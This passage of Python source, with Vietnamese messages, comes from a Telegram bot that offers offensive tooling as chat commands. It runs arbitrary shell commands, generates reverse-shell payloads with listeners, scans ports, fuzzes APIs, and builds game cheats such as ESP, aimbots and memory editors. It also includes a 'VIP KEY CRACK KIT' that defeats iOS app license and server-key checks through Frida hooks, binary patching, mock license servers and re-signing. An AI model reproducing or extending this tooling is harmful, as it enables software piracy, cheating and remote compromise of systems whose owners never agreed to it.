    await send_html(message.chat.id, "🔑 Nhập tên param (VD <code>license_key</code>):")


@dp.message(FuzzFlow.param, F.text, ~F.text.startswith("/"))
async def fsm_fuzz_param(message: Message, state: FSMContext) -> None:
    data = await state.get_data()
    await state.clear()
    status = await bot.send_message(message.chat.id, "💥 đang fuzz…")
    result = await fuzz_api_async(data.get("url", ""), message.text.strip())
    with contextlib.suppress(Exception):
        await bot.edit_message_text(message.chat.id, status.message_id,
                                    truncate(result, 3900),
                                    disable_web_page_preview=True)


# ═══════════════════════════════════════════════════════════════════════════════
# 26.15  LỆNH CŨ — NHÓM RAG + TIỆN ÍCH (5)
# ═══════════════════════════════════════════════════════════════════════════════
@dp.message(Command("learn_repo"))
async def cmd_learn_repo(message: Message, command: CommandObject) -> None:
    repo = (command.args or "").strip()
    if not repo:
        return await send_html(message.chat.id, "Dùng: <code>/learn_repo owner/repo</code>")
    status = await bot.send_message(message.chat.id, f"🧠 đang học {repo}…")
    try:
        count, note = await ingest_skill_repo(message.from_user.id, repo)
        await bot.edit_message_text(message.chat.id, status.message_id, note)
    except Exception as exc:  # noqa: BLE001
        with contextlib.suppress(Exception):
            await bot.edit_message_text(message.chat.id, status.message_id,
                                        f"❌ {truncate(str(exc), 300)}")


@dp.message(Command("forget_repo"))
async def cmd_forget_repo(message: Message, command: CommandObject) -> None:
    repo = (command.args or "").strip()
    if not repo:
        return await send_html(message.chat.id, "Dùng: <code>/forget_repo owner/repo</code>")
    forget_repo(message.from_user.id, repo)
    await send_html(message.chat.id, f"🧹 Đã xoá ký ức repo <code>{html_escape(repo)}</code>")


@dp.message(Command("list_skills"))
async def cmd_list_skills(message: Message) -> None:
    rows = list_skills(message.from_user.id)
    if not rows:
        return await send_html(
            message.chat.id,
            "📭 Chưa học repo nào.\nDùng <code>/learn_repo owner/repo</code> để nạp vào RAG.",
        )
    body = "\n".join(f"• <code>{html_escape(repo)}</code> — {count} chunk" for repo, count in rows)
    await send_html(message.chat.id,
                    f"🧠 <b>RAG skill ({RAG_BACKEND})</b>\n{body}\n\n"
                    f"Tổng: {sum(c for _, c in rows)} chunk")


@dp.message(Command("mode"))
async def cmd_mode(message: Message, command: CommandObject) -> None:
    arg = (command.args or "").strip().lower()
    if not arg:
        return await send_html(
            message.chat.id,
            f"🎛 mode hiện tại: <b>{get_mode(message.from_user.id)}</b>\n"
            "Đổi: <code>/mode normal|coder|god|hacker</code>")
    if arg not in MODE_HINTS:
        return await send_html(message.chat.id, "❌ Chỉ có: normal / coder / god / hacker")
    set_mode(message.from_user.id, arg)
    await send_html(message.chat.id, f"✅ mode = <b>{arg}</b> — {MODE_HINTS[arg]}")


@dp.message(Command("download"))
async def cmd_download(message: Message, command: CommandObject) -> None:
    raw = (command.args or "").strip()
    if not raw:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/download &lt;đường dẫn file&gt;</code>\n"
            "hoặc: <code>/download &lt;https://...&gt;</code> (tải URL, có SSRF guard)")
    # ── [VIP-INTEGRATION] nhánh URL ──────────────────────────────────────────
    if raw.lower().startswith(("http://", "https://")):
        if vip_downloader is None:
            return await send_html(message.chat.id, "❌ thiếu downloader.py")
        status = await bot.send_message(message.chat.id, "⬇️ Đang tải URL…")
        dest_dir = user_dir(message.from_user.id) / "downloads"
        res = await vip_downloader.download_url(raw, dest_dir)
        if status is not None:
            with contextlib.suppress(Exception):
                await bot.delete_message(message.chat.id, status.message_id)
        if not res.get("ok"):
            return await send_html(message.chat.id,
                                   "❌ " + html_escape(str(res.get("error") or "tải lỗi")))
        path = Path(res["path"])
        await send_html(message.chat.id,
                        f"✅ Đã tải <b>{html_escape(path.name)}</b> "
                        f"({human_bytes(res.get('size') or 0)})")
        ok = await send_doc(message.chat.id, path, f"📎 {path.name}")
        if not ok:
            await send_plain(message.chat.id, str(path))
        return
    try:
        target = _safe_workspace_path(raw)
    except V89Error as exc:
        return await send_html(message.chat.id, f"❌ {html_escape(str(exc))}")
    if not target.exists() or not target.is_file():
        return await send_html(message.chat.id, f"❌ Không thấy file <code>{html_escape(raw)}</code>")
    ok = await send_doc(message.chat.id, target, f"📎 {target.name}")
    if not ok:
        await send_html(message.chat.id, f"❌ Không gửi được ({human_bytes(target.stat().st_size)})")


# ═══════════════════════════════════════════════════════════════════════════════
# 26.16  LỆNH MỚI — shell / agent / script / game / memory / network / SOP
# ═══════════════════════════════════════════════════════════════════════════════
@dp.message(Command("shell"))
async def cmd_shell(message: Message, command: CommandObject) -> None:
    cmd = (command.args or "").strip()
    if not cmd:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/shell &lt;lệnh&gt;</code>\n"
            "VD: <code>/shell nm -D /path/binary | head -40</code>")
    status = await bot.send_message(message.chat.id, "⚡ chạy…")
    out = await ash(cmd, int(CFG.shell_timeout))
    with contextlib.suppress(Exception):
        await bot.edit_message_text(message.chat.id, status.message_id,
                                    code_block(out, 3800), disable_web_page_preview=True)


@dp.message(Command("ls"))
async def cmd_ls(message: Message, command: CommandObject) -> None:
    raw = (command.args or "").strip() or "."
    box = ToolBox41(message.from_user.id, message.chat.id)
    await send_html(message.chat.id, code_block(box.t_list_files({"path": raw}), 3500))


# [CRACK-REMOVED] @dp.message(Command("sym"))
async def cmd_sym(message: Message, command: CommandObject) -> None:
    args = (command.args or "").split(maxsplit=1)
    if len(args) < 2:
        return await send_html(message.chat.id,
                               "Dùng: <code>/sym &lt;file&gt; &lt;tên symbol&gt;</code>")
    status = await bot.send_message(message.chat.id, "🔎 tìm symbol…")
    out = await asyncio.to_thread(search_symbols_in, Path(args[0]), args[1])
    with contextlib.suppress(Exception):
        await bot.edit_message_text(message.chat.id, status.message_id, code_block(out, 3800))


@dp.message(Command("agent"))
async def cmd_agent(message: Message, command: CommandObject) -> None:
    task_text = (command.args or "").strip()
    if not task_text:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/agent &lt;nhiệm vụ&gt;</code>\n"
            "VD: <code>/agent quét port 10.0.0.5 rồi thử fuzz endpoint /api/verify</code>\n"
            "Agent tự chọn tool: shell, memory, patch, frida, port_scan, api_fuzz…")
    await _launch_legacy(message, f"🤖 Agent: {truncate(task_text, 32)}", op="agent",
                         task=task_text)


@dp.message(Command("script"))
async def cmd_script(message: Message, command: CommandObject) -> None:
    purpose = (command.args or "").strip()
    if not purpose:
        return await send_html(message.chat.id,
                               "Dùng: <code>/script &lt;mô tả script cần viết &amp; chạy&gt;</code>")
    await _launch_legacy(message, "📜 Script", op="script", purpose=purpose, language="python")


# [CRACK-REMOVED] @dp.message(Command("game"))
async def cmd_game(message: Message, command: CommandObject) -> None:
    args = (command.args or "").split(maxsplit=1)
    if not args:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/game &lt;tên game&gt; [esp|dll|aimbot|trainer|lua]</code>\n"
            "VD: <code>/game Free Fire esp</code>")
    kind = args[1].strip().lower() if len(args) > 1 else "esp"
    if kind not in GAME_KINDS:
        return await send_html(message.chat.id,
                               f"❌ loại phải là: {', '.join(GAME_KINDS)}")
    await _launch_legacy(message, f"🎮 {args[0]} · {kind}", op="game",
                         game=args[0], kind=kind)


@dp.message(Command("mem"))
async def cmd_mem(message: Message, command: CommandObject) -> None:
    args = (command.args or "").split(maxsplit=1)
    if not args:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/mem &lt;process&gt; [module]</code>\n"
            "VD: <code>/mem game.exe game.exe</code> — sinh tool đọc/ghi memory kiểu Cheat Engine.")
    await _launch_legacy(message, f"🧠 mem {args[0]}", op="memtool",
                         process=args[0], module=args[1] if len(args) > 1 else "")


@dp.message(Command("scan"))
async def cmd_scan(message: Message, command: CommandObject) -> None:
    args = (command.args or "").split(maxsplit=1)
    if not args:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/scan &lt;host&gt; [ports]</code>\n"
            "VD: <code>/scan 10.0.0.5 22,80,443</code> hoặc <code>/scan 10.0.0.5 1-1024</code>")
    await _launch_legacy(message, f"🌐 scan {args[0]}", op="scan",
                         host=args[0], ports=args[1] if len(args) > 1 else "")


@dp.message(Command("revshell"))
async def cmd_revshell(message: Message, command: CommandObject) -> None:
    args = (command.args or "").split()
    if len(args) < 2:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/revshell &lt;lhost&gt; &lt;lport&gt;</code>\n"
            "VD: <code>/revshell 1.2.3.4 4444</code> — sinh payload bash/python/php/powershell + listener.")
    script = revshell_script(args[0], int(parse_int(args[1], 4444)))
    path = user_dir(message.from_user.id) / "revshell.md"
    path.write_text(script, "utf-8")
    await send_html(message.chat.id, code_block(script, 3600))
    await send_doc(message.chat.id, path, "🐚 reverse shell + listener")


# [CRACK-REMOVED] @dp.message(Command("crack_sop"))
async def cmd_crack_sop(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    await _launch_legacy(message, "🧪 SOP crack 5 lớp", op="crack_sop", path=str(path))


# ── 2.3 · mục 1: crack IPA có server key (an toàn, chống crash) ──────────────
# [CRACK-REMOVED] @dp.message(Command("serverkey"))
async def cmd_serverkey(message: Message, command: CommandObject) -> None:
    path = await _need_file(message)
    if not path:
        return
    args = (command.args or "").split()
    udid = args[0] if args else ""
    await _launch_legacy(message, "🔥 Crack IPA + server key", op="serverkey_crack",
                         path=str(path), udid=udid)


# ═══════════════════════════════════════════════════════════════════════════════
# 2.4 · VIP_KEY_COMMANDS — CRACK KEY IPA + SERVER KEY (bản đầy đủ, chống crash)
#   /keyvip · /keyclass · /hookvip · /mockvip · /resignvip · /decryptvip · /offsetfix
# ═══════════════════════════════════════════════════════════════════════════════
VIP_USAGE = (
    "🔑 <b>VIP KEY CRACK KIT</b> — crack IPA có server key, chống crash\n"
    "Gửi file <code>.ipa</code> lên trước, rồi:\n"
    "• <code>/keyvip [udid]</code> — full: phân loại key → hook → patch → ký lại → mock + báo cáo\n"
    "• <code>/keyclass</code> — chỉ chẩn đoán loại key (UDID / JWT / license / FairPlay…)\n"
    "• <code>/hookvip [udid]</code> — sinh bộ hook Frida (net · crypto · sig · license · udid)\n"
    "• <code>/mockvip [port]</code> — sinh mock license server (replay + mã hoá lại)\n"
    "• <code>/resignvip</code> — strip chữ ký cũ + entitlements + ký lại\n"
    "• <code>/decryptvip &lt;base64|hex&gt; [key_hex]</code> — giải mã 1 blob\n"
    "• <code>/decryptvip capture.jsonl</code> — giải mã cả file capture của hook\n"
    "• <code>/offsetfix &lt;vaddr&gt; &lt;expect_hex&gt; &lt;new_hex&gt;</code> — vá 1 chỗ, tự dò offset lệch"
)


def _vip_work(user_id: int, name: str) -> Path:
    return user_dir(user_id) / "vip" / f"{slugify(name)}_{int(time.time())}"


# [CRACK-REMOVED] @dp.message(Command("keyvip"))
async def cmd_keyvip(message: Message, command: CommandObject) -> None:
    if _vip is None:
        return await send_html(message.chat.id, "❌ thiếu module rekit_vip.py")
    path = await _need_file(message)
    if not path or not zipfile.is_zipfile(path):
        return await send_html(message.chat.id, VIP_USAGE)
    arg = (command.args or "").strip()
    parts = [x for x in arg.split() if x]
    no_inject = any(x in ("--noinject", "-ni", "noinject") for x in parts)
    parts = [x for x in parts if x not in ("--noinject", "-ni", "noinject")]
    udid = parts[0] if parts else ""
    work = _vip_work(message.from_user.id, path.stem)
    note = await bot.send_message(
        message.chat.id,
        "🔬 B1/4 · phân loại server key (UDID / JWT / license / FairPlay) + bóc endpoint…")
    try:
        res = await run_in_thread(_vip.vip_pipeline, path, work, udid)
    except Exception as exc:  # noqa: BLE001
        log.exception("keyvip lỗi")
        return await send_html(message.chat.id, f"❌ lỗi xử lý: {html_escape(str(exc)[:300])}")
    if not res.get("ok"):
        await note.edit_text(f"❌ {res.get('error')}")
        return await send_html(message.chat.id,
                               "Gợi ý: file phải là <code>.ipa</code> thật (Payload/*.app). "
                               "Gõ /keyclass để xem chẩn đoán chi tiết.")
    with contextlib.suppress(Exception):
        await note.edit_text(f"✅ xong · {_vip.summarize(res)}")
    await send_html(message.chat.id, truncate(res.get("report") or "", 3200))
    if res.get("zip") and Path(res["zip"]).exists():
        await send_doc(message.chat.id, Path(res["zip"]), "📦 VIP kit (hooks + tools + báo cáo)")
    if res.get("patched_ipa") and Path(res["patched_ipa"]).exists():
        await send_doc(message.chat.id, Path(res["patched_ipa"]), "💊 IPA đã patch")


# [CRACK-REMOVED] @dp.message(Command("vipauto"))
async def cmd_vipauto(message: Message, command: CommandObject) -> None:
    """Mục 4: soi app thật → hook đúng selector → patch đúng IMP → mock → ký."""
    if _vauto is None:
        return await send_html(message.chat.id, "❌ thiếu module vip_auto.py")
    path = await _need_file(message)
    if not path or not zipfile.is_zipfile(path):
        return await send_html(message.chat.id, VIP_USAGE)
    arg = (command.args or "").strip()
    parts = [x for x in arg.split() if x]
    no_inject = any(x in ("--noinject", "-ni", "noinject") for x in parts)
    parts = [x for x in parts if x not in ("--noinject", "-ni", "noinject")]
    udid = parts[0] if parts else ""
    work = _vip_work(message.from_user.id, path.stem)
    note = await bot.send_message(
        message.chat.id,
        "🔬 B1/5 · soi app: ObjC class, method, symbol, endpoint, FairPlay…")
    try:
        res = await run_in_thread(
            functools.partial(_vauto.auto_crack, path, work, udid,
                              do_inject=not no_inject))
    except Exception as exc:  # noqa: BLE001
        log.exception("vipauto lỗi")
        return await send_html(message.chat.id, f"❌ lỗi xử lý: {html_escape(str(exc)[:300])}")
    if not res.get("ok"):
        await note.edit_text(f"❌ {res.get('error')}")
        return await send_html(message.chat.id,
                               "Gợi ý: file phải là <code>.ipa</code> thật (Payload/*.app). "
                               "Gõ /keyclass để xem chẩn đoán chi tiết.")
    with contextlib.suppress(Exception):
        await note.edit_text(f"✅ xong · {_vauto.summarize(res)}")
    await send_html(message.chat.id, truncate(res.get("report") or "", 3400))
    if res.get("zip") and Path(res["zip"]).exists():
        await send_doc(message.chat.id, Path(res["zip"]),
                       "📦 VIP AUTO kit (hook + mock + báo cáo)")
    if res.get("artifact") and Path(res["artifact"]).exists():
        await send_doc(message.chat.id, Path(res["artifact"]), "💊 IPA đã vá + ký")


@dp.message(Command("signipa"))
async def cmd_signipa(message: Message, command: CommandObject) -> None:
    """Ký lại IPA không cần macOS: ldid/codesign/zsign nếu có, không thì ad-hoc nội bộ."""
    if _ipasign is None:
        return await send_html(message.chat.id, "❌ thiếu module ipasign.py")
    path = await _need_file(message)
    if not path or not zipfile.is_zipfile(path):
        return await send_html(message.chat.id, VIP_USAGE)
    work = _vip_work(message.from_user.id, path.stem)
    note = await bot.send_message(
        message.chat.id, "✍️ đang strip chữ ký cũ + ký lại (ldid/codesign/adhoc)…")
    res = await run_in_thread(_ipasign.sign_ipa, path, work)
    if not res.get("ok"):
        await note.edit_text(f"❌ {res.get('error')}")
        return
    v = res.get("verify") or {}
    with contextlib.suppress(Exception):
        await note.edit_text(f"✅ {_ipasign.summarize(res)}")
    await send_html(
        message.chat.id,
        f"✍️ <b>Ký lại xong</b> — {res.get('tool')}\n"
        f"bundle: <code>{html_escape(str(res.get('bundle_id') or '?'))}</code>\n"
        f"binary đã ký: {len(res.get('signed') or [])} · page hash OK: {v.get('n_code')} · "
        f"lỗi page: {v.get('bad_pages')}\n"
        "Cài: <code>ideviceinstaller -i &lt;file.ipa&gt;</code> hoặc AltStore/Sideloadly.")
    if res.get("artifact") and Path(res["artifact"]).exists():
        await send_doc(message.chat.id, Path(res["artifact"]), "✍️ IPA đã ký lại")


# [CRACK-REMOVED] @dp.message(Command("keyclass"))
async def cmd_keyclass(message: Message) -> None:
    if _vip is None:
        return await send_html(message.chat.id, "❌ thiếu module rekit_vip.py")
    path = await _need_file(message)
    if not path or not zipfile.is_zipfile(path):
        return await send_html(message.chat.id, VIP_USAGE)
    work = _vip_work(message.from_user.id, path.stem)
    res = await run_in_thread(_vip.classify_ipa, path, work)
    if not res.get("ok"):
        return await send_html(message.chat.id, f"❌ {html_escape(str(res.get('error')))}")
    await send_html(message.chat.id, "<pre>" + html_escape(truncate(res.get("report") or "", 3600)) + "</pre>")


# [CRACK-REMOVED] @dp.message(Command("hookvip"))
async def cmd_hookvip(message: Message, command: CommandObject) -> None:
    if _vip is None:
        return await send_html(message.chat.id, "❌ thiếu module rekit_vip.py")
    path = await _need_file(message)
    if not path:
        return await send_html(message.chat.id, VIP_USAGE)
    arg = (command.args or "").strip()
    parts = [x for x in arg.split() if x]
    no_inject = any(x in ("--noinject", "-ni", "noinject") for x in parts)
    parts = [x for x in parts if x not in ("--noinject", "-ni", "noinject")]
    udid = parts[0] if parts else ""
    work = _vip_work(message.from_user.id, path.stem)
    note = await bot.send_message(message.chat.id, "📜 đang sinh hook Frida…")
    kit = await run_in_thread(_vip.build_kit, path, work, udid)
    if not kit.get("ok"):
        await note.edit_text(f"❌ {kit.get('error')}")
        return
    bad = [k for k, v in (kit.get("js_checks") or {}).items() if not v.get("ok")]
    z = Path(kit["kit"]) / "hooks.zip"
    with zipfile.ZipFile(z, "w", zipfile.ZIP_DEFLATED) as zf:
        for f in (Path(kit["kit"]) / "hooks").glob("*.js"):
            zf.write(f, f.name)
    await note.edit_text("✅ hook xong")
    await send_html(
        message.chat.id,
        f"📜 <b>Hook pack</b> — bundle <code>{html_escape(kit['config'].get('bundle_id') or '?')}</code>\n"
        f"UDID ghim: <code>{html_escape(kit['config'].get('udid') or '')}</code>\n"
        f"JS syntax: {'OK' if not bad else 'LỖI ' + ', '.join(bad)}\n"
        "Chạy: <code>frida -U -f &lt;bundle&gt; -l full_hook.js --no-pause</code>")
    await send_doc(message.chat.id, z, "📜 hooks.zip")


# [CRACK-REMOVED] @dp.message(Command("mockvip"))
async def cmd_mockvip(message: Message, command: CommandObject) -> None:
    if _vip is None:
        return await send_html(message.chat.id, "❌ thiếu module rekit_vip.py")
    path = _current_file(message.from_user.id)
    arg = (command.args or "").strip()
    port = int(arg) if arg.isdigit() else 8080
    endpoints, bundle, kind = [], "", "unknown"
    if path and zipfile.is_zipfile(path):
        work = _vip_work(message.from_user.id, path.stem)
        cls = await run_in_thread(_vip.classify_ipa, path, work)
        if cls.get("ok"):
            endpoints = cls.get("endpoints") or []
            bundle = cls.get("bundle_id") or ""
            kind = cls.get("kind") or "unknown"
    code = _vip.gen_mock_server(port, endpoints, "", bundle, kind,
                                path.name if path else "")
    out_dir = user_dir(message.from_user.id) / "vip"
    out_dir.mkdir(parents=True, exist_ok=True)
    out = out_dir / "mock_server.py"
    out.write_text(code, "utf-8")
    await send_html(
        message.chat.id,
        f"🧪 <b>Mock license server</b> · port {port}\n"
        f"Bundle: <code>{html_escape(bundle or '?')}</code> · loại key: {html_escape(kind)}\n"
        f"Endpoint seed: {len(endpoints)}\n"
        "Chạy: <code>python3 mock_server.py --replay capture.jsonl</code>\n"
        "Trỏ app về mock: <code>frida -U -f &lt;bundle&gt; -l redirect_hook.js</code>")
    await send_doc(message.chat.id, out, "🧪 mock_server.py")


# [CRACK-REMOVED] @dp.message(Command("resignvip"))
async def cmd_resignvip(message: Message) -> None:
    if _vip is None:
        return await send_html(message.chat.id, "❌ thiếu module rekit_vip.py")
    path = await _need_file(message)
    if not path or not zipfile.is_zipfile(path):
        return await send_html(message.chat.id, VIP_USAGE)
    note = await bot.send_message(message.chat.id, "🖋 strip chữ ký cũ + entitlements…")
    res = await run_in_thread(_vip.resign_ipa, path, _vip_work(message.from_user.id, path.stem))
    if res.get("ok"):
        await note.edit_text("✅ đã ký lại")
        await send_html(message.chat.id,
                        f"🖋 <b>Ký lại OK</b> bằng <code>{html_escape(str(res.get('tool')))}</code>")
    else:
        await note.edit_text("⚠️ đã strip chữ ký nhưng chưa ký được")
        await send_html(message.chat.id,
                        "🖋 Đã strip chữ ký cũ + tạo <code>entitlements.plist</code>.\n"
                        "Máy này không có <code>ldid</code>/<code>codesign</code> (chỉ có trên macOS) → "
                        "dùng <code>tools/resign.sh</code> trong kit, hoặc sideload bằng AltStore/Sideloadly.")
    if res.get("artifact") and Path(res["artifact"]).exists():
        await send_doc(message.chat.id, Path(res["artifact"]), "📦 IPA đã strip/ký")


@dp.message(Command("decryptvip"))
async def cmd_decryptvip(message: Message, command: CommandObject) -> None:
    if _vip is None:
        return await send_html(message.chat.id, "❌ thiếu module rekit_vip.py")
    args = (command.args or "").strip().split()
    if not args:
        return await send_html(message.chat.id, VIP_USAGE)
    target = args[0]
    key_hex = args[1] if len(args) > 1 else ""
    keys = []
    if key_hex:
        raw = _vip._hexd(key_hex)
        if raw:
            keys = [raw]
        else:
            await send_html(message.chat.id, "⚠️ key không phải hex hợp lệ")
    if Path(target).exists():
        res = await run_in_thread(_vip.analyse_capture, Path(target), keys, [])
        if not res.get("ok"):
            return await send_html(message.chat.id, f"❌ {html_escape(str(res.get('error')))}")
        lines = [f"📥 {res['events']} event · giải được {res['decrypted']} body"]
        for it in (res.get("items") or [])[:8]:
            if not isinstance(it, dict):
                continue
            body = it.get("resp_body_dec") or it.get("body_dec") or it.get("resp_body_plain") or ""
            lines.append(f"· {html_escape(str(it.get('tag')))} {html_escape(str(it.get('url'))[:70])}"
                         + (f"\n  <code>{html_escape(truncate(body, 300))}</code>" if body else ""))
        lines.append("\nDùng lại key runtime: /decryptvip " + html_escape(Path(target).name) + " &lt;key_hex&gt;")
        return await send_html(message.chat.id, "\n".join(lines))
    raw = _vip._b64d(target) or _vip._hexd(target)
    if not raw:
        return await send_html(message.chat.id, "❌ blob không phải base64/hex hợp lệ")
    res = await run_in_thread(_vip.decrypt_blob, raw, keys, [])
    if not res.get("ok"):
        return await send_html(message.chat.id, f"❌ {html_escape(str(res.get('error')))}")
    await send_html(
        message.chat.id,
        f"🔓 <b>Giải được</b> · {html_escape(str(res.get('how')))} · "
        f"mode {html_escape(str(res.get('mode') or '?'))}\n"
        f"<code>{html_escape(truncate(res.get('text') or '', 3000))}</code>")


@dp.message(Command("offsetfix"))
async def cmd_offsetfix(message: Message, command: CommandObject) -> None:
    if _vip is None:
        return await send_html(message.chat.id, "❌ thiếu module rekit_vip.py")
    parts = (command.args or "").split()
    if len(parts) < 3:
        return await send_html(message.chat.id,
                               "Dùng: <code>/offsetfix &lt;vaddr|offset&gt; &lt;expect_hex&gt; &lt;new_hex&gt;</code>\n"
                               "VD: <code>/offsetfix 0x1000041a0 00008052c0035fd6 20008052c0035fd6</code>")
    path = await _need_file(message)
    if not path:
        return
    try:
        where = int(parts[0], 16) if parts[0].lower().startswith("0x") else int(parts[0])
    except ValueError:
        return await send_html(message.chat.id, "❌ địa chỉ không hợp lệ")
    patch = {"label": "offsetfix", "expect": parts[1], "bytes": parts[2]}
    patch["vaddr" if where >= 0x100000000 else "offset"] = where
    res = await run_in_thread(_vip.patch_vip, path, [patch], _vip_work(message.from_user.id, path.stem))
    if not res.get("ok"):
        return await send_html(
            message.chat.id,
            f"❌ {html_escape(str(res.get('error')))}\n"
            + ("\n" + html_escape(str(res.get("failed"))) if res.get("failed") else ""))
    healed = res.get("healed") or []
    await send_html(
        message.chat.id,
        f"✅ vá {res.get('count')} chỗ · backup <code>{html_escape(Path(res.get('backup','')).name)}</code>"
        + (f"\n🔧 auto-heal: {html_escape(str(healed))}" if healed else ""))


# ── 2.3 · mục 3: sửa source đa ngôn ngữ trong zip ───────────────────────────
# [CRACK-REMOVED] @dp.message(Command("srcpatch"))
async def cmd_srcpatch(message: Message, command: CommandObject) -> None:
    if _srcpatch is None:
        return await send_html(message.chat.id, "❌ thiếu module srcpatch.py")
    arg = (command.args or "").strip()
    path = _current_file(message.from_user.id)
    if not path or not Path(path).exists() or not zipfile.is_zipfile(path):
        return await send_html(
            message.chat.id,
            "📦 Gửi file .zip (source dự án) lên trước, rồi dùng:\n"
            "<code>/srcpatch</code> — xem cấu trúc file/hàm\n"
            "<code>/srcpatch &lt;yêu cầu sửa&gt;</code> — AI đề xuất + patch an toàn\n"
            "VD: <code>/srcpatch đổi bundle id thành com.new.app</code>")
    if not arg:
        summary = await run_in_thread(_srcpatch.structure_summary, Path(path))
        return await send_html(message.chat.id, "<pre>" + html_escape(truncate(summary, 3500)) + "</pre>")
    await _launch_legacy(message, "🧩 Srcpatch zip", op="srcpatch",
                         path=str(path), instruction=arg)


@dp.message(Command("migrate"))
async def cmd_migrate(message: Message, command: CommandObject) -> None:
    raw = (command.args or "").strip()
    status = await bot.send_message(message.chat.id, "📥 đang migrate memory.db…")
    result = await run_in_thread(migrate_legacy_memory, Path(raw) if raw else None)
    with contextlib.suppress(Exception):
        await bot.edit_message_text(message.chat.id, status.message_id, result,
                                    disable_web_page_preview=True)


@dp.message(Command("deb"))
async def cmd_deb(message: Message, command: CommandObject) -> None:
    args = (command.args or "").split(maxsplit=1)
    if len(args) < 2:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/deb &lt;pkg_name&gt; &lt;file&gt;</code>\n"
            "Đóng file vào .deb (iphoneos-arm) đặt tại <code>/usr/local/bin/</code>.")
    src = Path(args[1])
    if not src.is_absolute():
        src = next((c for c in (Path(args[1]), BASE / args[1]) if c.exists()), Path(args[1]))
    if not src.exists():
        return await send_html(message.chat.id, f"❌ không thấy file {args[1]}")
    pkg = slugify(args[0], 24)
    await _launch_legacy(message, f"📦 deb {pkg}", op="deb", pkg=pkg,
                         files={f"usr/local/bin/{src.name}": src.read_text("utf-8", "replace")})


@dp.message(Command("rag"))
async def cmd_rag(message: Message, command: CommandObject) -> None:
    query = (command.args or "").strip()
    if not query:
        return await send_html(
            message.chat.id,
            f"🧠 RAG backend: <b>{RAG_BACKEND}</b>\n"
            "Dùng: <code>/rag &lt;từ khóa&gt;</code> để tra ký ức + repo đã học.")
    hits = rag_search(message.from_user.id, query, k=6)
    if not hits:
        return await send_html(message.chat.id, "📭 Không có kết quả trong RAG.")
    body = "\n\n".join(
        f"<b>[{h['score']:.3f}]</b> <code>{html_escape(h['source'])}</code>\n"
        f"{html_escape(truncate(h['text'], 600))}" for h in hits)
    await send_html(message.chat.id, f"🧠 <b>RAG · {html_escape(query)}</b>\n\n{body}")


# ── alias 2 lệnh bản cũ (giữ đúng tên, không đổi hành vi) ────────────────────
@dp.message(Command("get_strings"))
async def cmd_get_strings(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    if path.suffix.lower() in (".ipa", ".zip"):
        return await _launch_legacy(message, "🔍 Strings IPA", op="strings_ipa", path=str(path))
    box = ToolBox41(message.from_user.id, message.chat.id)
    await send_html(message.chat.id,
                    code_block(box.t_strings({"path": str(path), "pattern": None, "limit": 200}),
                               3500))


@dp.message(Command("frida_gen"))
async def cmd_frida_gen(message: Message, state: FSMContext) -> None:
    await state.set_state(HookFlow.cls)
    await send_html(message.chat.id,
                    "🧬 Nhập tên Class (VD <code>AppDelegate</code>) — gõ /cancel để hủy:")


# ═══════════════════════════════════════════════════════════════════════════════
# 26.13  2.5 · SMART ROUTER — câu tự do → đúng việc (mục A)
# ═══════════════════════════════════════════════════════════════════════════════
SMART_PENDING: Dict[int, Dict[str, Any]] = {}
SMART_MIN_CONF = 0.62
# SMART_ROUTER=0 → tắt định tuyến câu tự do (chỉ dùng /lệnh), mặc định bật
SMART_ROUTER_ON = str(os.getenv("SMART_ROUTER", "1")).strip().lower() not in (
    "0", "false", "no", "off")


def _cmdobj(name: str, args: str = "") -> CommandObject:
    try:
        return CommandObject(prefix="/", command=name, args=args)
    except TypeError:  # pragma: no cover - aiogram cũ
        return CommandObject(prefix="/", command=name, mention=None, args=args)  # type: ignore[call-arg]


def _smart_args(dec: Dict[str, Any]) -> str:
    """Dựng chuỗi args cho handler cũ từ tham số router bóc được."""
    pl = dec.get("payload") or {}
    intent = dec.get("intent")
    if intent in ("keyvip", "hookvip", "serverkey", "keyclass", "vipauto"):
        return str(pl.get("udid") or "")
    if intent == "offsetfix":
        return f"{pl.get('offset') or ''} {pl.get('expect') or ''} {pl.get('new_bytes') or ''}".strip()
    if intent == "decryptvip":
        return str(pl.get("data") or "")
    if intent == "disasm":
        return f"{pl.get('offset') or '0x100004000'} 32"
    if intent == "mockvip":
        return str(pl.get("port") or "")
    return ""


SMART_DIRECT: Dict[str, Tuple[Any, bool]] = {
    "help": (cmd_help, False), "status": (cmd_status, False),
    "quota": (cmd_quota, False), "toolchains": (cmd_toolchains, False),
    "models": (cmd_models, False), "test_api": (cmd_test_api, False),
    "snippets": (cmd_snippets, False), "list_skills": (cmd_list_skills, False),
    "apk": (cmd_apk, True), "disasm": (cmd_disasm, True),
    "ls": (cmd_ls, True), "mode": (cmd_mode, True), "info": (cmd_info, False),
}


SMART_OPS: Dict[str, str] = {
        "autocrack": "autocrack", "crack_static": "crack_static",
        "crack_sop": "crack_sop", "serverkey": "serverkey_crack",
        "keyvip": "keyvip", "keyclass": "keyclass", "hookvip": "hookvip",
        "vipauto": "vipauto",
        "mockvip": "mockvip", "resignvip": "resignvip", "decryptvip": "decryptvip",
        "offsetfix": "offsetfix", "srcpatch": "srcpatch", "deeppy": "deepan",
        "inject_frida": "inject_frida", "owngate": "owngate", "gate": "owngate",
        "patch_key": "patch_key",
        "extract_api": "extract_api", "game": "game", "mem": "memtool",
        "scan": "scan", "script": "script", "deb": "deb", "pack": "pack",
        "integrate": "integrate", "frida_hook": "frida_full",
        "frida_full": "frida_full", "frida_dump": "frida_full",
        "frida_ssl": "frida_full",
        "u1": "u1", "u1net": "u1net", "u1state": "u1state", "u1anti": "u1anti",
        "u1inject": "u1inject", "universal": "u1", "runtime": "u1",
        "u2": "u2", "u2_flutter": "u2_flutter", "u2_unity": "u2_unity",
        "u2_swift": "u2_swift", "u2_hermes": "u2_hermes", "u2_native": "u2_native",
        "u2flatten": "u2", "u2what": "u2", "u2whats": "u2",
        "mega": "mega", "lccrack": "lccrack",
        "ipamaster": "ipa_master_crack", "ipa_master_crack": "ipa_master_crack",
    }


async def smart_dispatch(message: Message, dec: Dict[str, Any]) -> None:
